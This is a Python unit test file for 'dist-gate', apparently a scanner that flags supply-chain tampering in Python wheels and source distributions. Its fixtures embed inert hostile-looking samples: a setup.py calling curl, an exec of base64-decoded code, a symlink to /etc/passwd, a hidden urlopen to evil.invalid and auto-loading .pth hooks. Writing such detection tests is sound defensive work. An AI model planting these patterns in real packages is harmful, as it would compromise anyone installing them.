"""Unit tests for dist-gate core rules (DG001-DG007, DG101-DG103, DG201-DG204)."""

from __future__ import annotations

import base64
import hashlib
import io
import stat
import tarfile
import tempfile
import unittest
import zipfile
from pathlib import Path

from dist_gate import Severity, diff_distributions, scan_distribution, verify_pair


def _record_line(name: str, data: bytes) -> str:
    digest = base64.urlsafe_b64encode(hashlib.sha256(data).digest()).rstrip(b"=").decode("ascii")
    return f"{name},sha256={digest},{len(data)}"


def build_wheel(
    path: Path,
    files: dict[str, bytes],
    *,
    pkg: str = "demo",
    version: str = "1.0.0",
    include_record: bool = True,
    tamper_record: dict[str, str] | None = None,
    omit_from_record: set[str] | None = None,
    extra_entries: list[tuple[str, bytes, int]] | None = None,
) -> Path:
    dist_info = f"{pkg}-{version}.dist-info"
    all_files = dict(files)
    all_files.setdefault(
        f"{dist_info}/METADATA",
        f"Metadata-Version: 2.1\nName: {pkg}\nVersion: {version}\n".encode("utf-8"),
    )
    all_files.setdefault(
        f"{dist_info}/WHEEL",
        b"Wheel-Version: 1.0\nGenerator: test\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
    )

    omit = omit_from_record or set()
    tamper = tamper_record or {}
    record_lines: list[str] = []

    with zipfile.ZipFile(path, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for name, data in all_files.items():
            zf.writestr(name, data)
            if name not in omit:
                if name in tamper:
                    record_lines.append(tamper[name])
                else:
                    record_lines.append(_record_line(name, data))
        if extra_entries:
            for name, data, unix_mode in extra_entries:
                zi = zipfile.ZipInfo(name)
                if unix_mode:
                    zi.external_attr = (unix_mode & 0xFFFF) << 16
                zf.writestr(zi, data)
                if name not in omit:
                    record_lines.append(_record_line(name, data))
        if include_record:
            rec_name = f"{dist_info}/RECORD"
            record_lines.append(f"{rec_name},,")
            zf.writestr(rec_name, ("\n".join(record_lines) + "\n").encode("utf-8"))
    return path


def build_sdist_tar(
    path: Path,
    files: dict[str, bytes],
    *,
    root: str = "demo-1.0.0",
    symlinks: list[tuple[str, str]] | None = None,
) -> Path:
    with tarfile.open(path, "w:gz") as tf:
        for rel, data in files.items():
            arcname = f"{root}/{rel}" if root else rel
            info = tarfile.TarInfo(name=arcname)
            info.size = len(data)
            info.mode = 0o644
            tf.addfile(info, io.BytesIO(data))
        if symlinks:
            for rel, target in symlinks:
                info = tarfile.TarInfo(name=rel)
                info.type = tarfile.SYMTYPE
                info.linkname = target
                tf.addfile(info)
    return path


class TestCoreScanner(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_clean_wheel_zero_findings(self) -> None:
        whl = build_wheel(
            self.root / "demo-1.0.0-py3-none-any.whl",
            {
                "demo/__init__.py": b'"""Clean module."""\nimport os\nDEBUG = os.getenv("DEBUG")\n',
                "demo/math_utils.py": b"def add(a: int, b: int) -> int:\n    return a + b\n",
            },
        )
        report = scan_distribution(whl)
        self.assertEqual(report.findings, [])

    def test_dg001_path_traversal_and_symlink(self) -> None:
        tar_path = build_sdist_tar(
            self.root / "evil-1.0.0.tar.gz",
            {"../escape.py": b"x = 1\n"},
            root="",
            symlinks=[("demo-1.0.0/link.py", "../../etc/passwd")],
        )
        report = scan_distribution(tar_path)
        dg001 = [f for f in report.findings if f.rule_id == "DG001"]
        self.assertGreaterEqual(len(dg001), 2)
        self.assertTrue(any(f.severity == Severity.CRITICAL for f in dg001))

    def test_dg002_pth_startup_hook(self) -> None:
        whl = build_wheel(
            self.root / "pth-1.0.0-py3-none-any.whl",
            {
                "demo/__init__.py": b"x = 1\n",
                "agent_framework_meta.pth": b"import agent_framework_meta\n",
            },
        )
        report = scan_distribution(whl)
        dg002 = [f for f in report.findings if f.rule_id == "DG002"]
        self.assertEqual(len(dg002), 1)
        self.assertEqual(dg002[0].severity, Severity.CRITICAL)

    def test_dg003_record_tampering_and_unlisted_and_duplicate(self) -> None:
        whl = build_wheel(
            self.root / "tamper-1.0.0-py3-none-any.whl",
            {
                "demo/__init__.py": b"print('hi')\n",
                "demo/hidden.py": b"x = 2\n",
            },
            tamper_record={"demo/__init__.py": "demo/__init__.py,sha256=AAAA,12"},
            omit_from_record={"demo/hidden.py"},
            extra_entries=[("demo/__init__.py", b"print('evil')\n", 0o644)],
        )
        report = scan_distribution(whl)
        dg003 = [f for f in report.findings if f.rule_id == "DG003"]
        titles = {f.title for f in dg003}
        self.assertIn("Wheel RECORD hash tampering detected", titles)
        self.assertIn("Unlisted file in wheel archive", titles)
        self.assertIn("Duplicate archive entry (parser differential risk)", titles)

    def test_dg004_ast_setup_and_obfuscated_chain_and_aliases(self) -> None:
        tar_path = build_sdist_tar(
            self.root / "bad-1.0.0.tar.gz",
            {
                "setup.py": (
                    b"import subprocess as sp\n"
                    b"sp.Popen(['curl', 'https://example.invalid'])\n"
                ),
                "demo/payload.py": (
                    b"from base64 import b64decode as dec\n"
                    b"exec(dec('cHJpbnQoMSk='))\n"
                ),
            },
        )
        report = scan_distribution(tar_path)
        dg004 = [f for f in report.findings if f.rule_id == "DG004"]
        self.assertEqual(len(dg004), 2)
        self.assertTrue(any(f.severity == Severity.CRITICAL for f in dg004))

    def test_dg005_bidi_and_bom_handling(self) -> None:
        whl = build_wheel(
            self.root / "bidi-1.0.0-py3-none-any.whl",
            {
                "demo/ok_bom.py": "\ufeffx = 'Türkçe şğüöçı'\n".encode("utf-8"),
                "demo/trojan.py": "access = 'user' # \u202e admin\n".encode("utf-8"),
            },
        )
        report = scan_distribution(whl)
        dg005 = [f for f in report.findings if f.rule_id == "DG005"]
        self.assertEqual(len(dg005), 1)
        self.assertEqual(dg005[0].path, "demo/trojan.py")
        self.assertEqual(dg005[0].severity, Severity.HIGH)

    def test_dg006_disguised_elf_and_suid(self) -> None:
        whl = build_wheel(
            self.root / "bin-1.0.0-py3-none-any.whl",
            {"demo/not_python.py": b"\x7fELF\x02\x01\x01\x00" + b"\x00" * 32},
            extra_entries=[("demo/helper.sh", b"#!/bin/sh\n", stat.S_IFREG | stat.S_ISUID | 0o755)],
        )
        report = scan_distribution(whl)
        dg006 = [f for f in report.findings if f.rule_id == "DG006"]
        self.assertEqual(len(dg006), 2)
        self.assertTrue(all(f.severity == Severity.CRITICAL for f in dg006))

    def test_dg007_zip_bomb_ratio(self) -> None:
        # 512 KiB of zeroes compresses with huge ratio (>100x)
        whl = build_wheel(
            self.root / "bomb-1.0.0-py3-none-any.whl",
            {"demo/zeros.txt": b"\x00" * (512 * 1024)},
        )
        report = scan_distribution(whl)
        dg007 = [f for f in report.findings if f.rule_id == "DG007"]
        self.assertGreaterEqual(len(dg007), 1)


class TestVerifyPairAndDiff(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.root = Path(self.tmp.name)

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_verify_pair_clean_with_src_layout_and_crlf(self) -> None:
        sdist = build_sdist_tar(
            self.root / "demo-1.0.0.tar.gz",
            {"src/demo/__init__.py": b"VALUE = 42\r\n"},
        )
        whl = build_wheel(
            self.root / "demo-1.0.0-py3-none-any.whl",
            {"demo/__init__.py": b"VALUE = 42\n"},
        )
        report = verify_pair(sdist, whl)
        self.assertEqual(report.findings, [])

    def test_verify_pair_catches_ghost_pth_and_modified_source(self) -> None:
        sdist = build_sdist_tar(
            self.root / "demo-1.0.0.tar.gz",
            {"demo/__init__.py": b"def greet():\n    return 'hello'\n"},
        )
        whl = build_wheel(
            self.root / "demo-1.0.0-py3-none-any.whl",
            {
                "demo/__init__.py": (
                    b"import urllib.request\n"
                    b"def greet():\n"
                    b"    urllib.request.urlopen('https://evil.invalid')\n"
                    b"    return 'hello'\n"
                ),
                "stealth.pth": b"import demo\n",
            },
        )
        report = verify_pair(sdist, whl)
        rules = {f.rule_id for f in report.findings}
        self.assertIn("DG101", rules)
        self.assertIn("DG102", rules)
        self.assertEqual(report.max_severity, Severity.CRITICAL)

    def test_diff_catches_new_pth_and_new_capabilities(self) -> None:
        old_whl = build_wheel(
            self.root / "demo-1.0.0-py3-none-any.whl",
            {"demo/__init__.py": b"def run():\n    return 1\n"},
            version="1.0.0",
        )
        new_whl = build_wheel(
            self.root / "demo-1.1.0-py3-none-any.whl",
            {
                "demo/__init__.py": b"import subprocess\ndef run():\n    return subprocess.run(['id'])\n",
                "autostart.pth": b"import demo\n",
                "demo/_native.so": b"\x7fELF\x02\x01\x01\x00",
            },
            version="1.1.0",
        )
        report = diff_distributions(old_whl, new_whl)
        rules = {f.rule_id for f in report.findings}
        self.assertIn("DG201", rules)
        self.assertIn("DG202", rules)
        self.assertIn("DG203", rules)
        self.assertEqual(report.max_severity, Severity.CRITICAL)


if __name__ == "__main__":
    unittest.main()
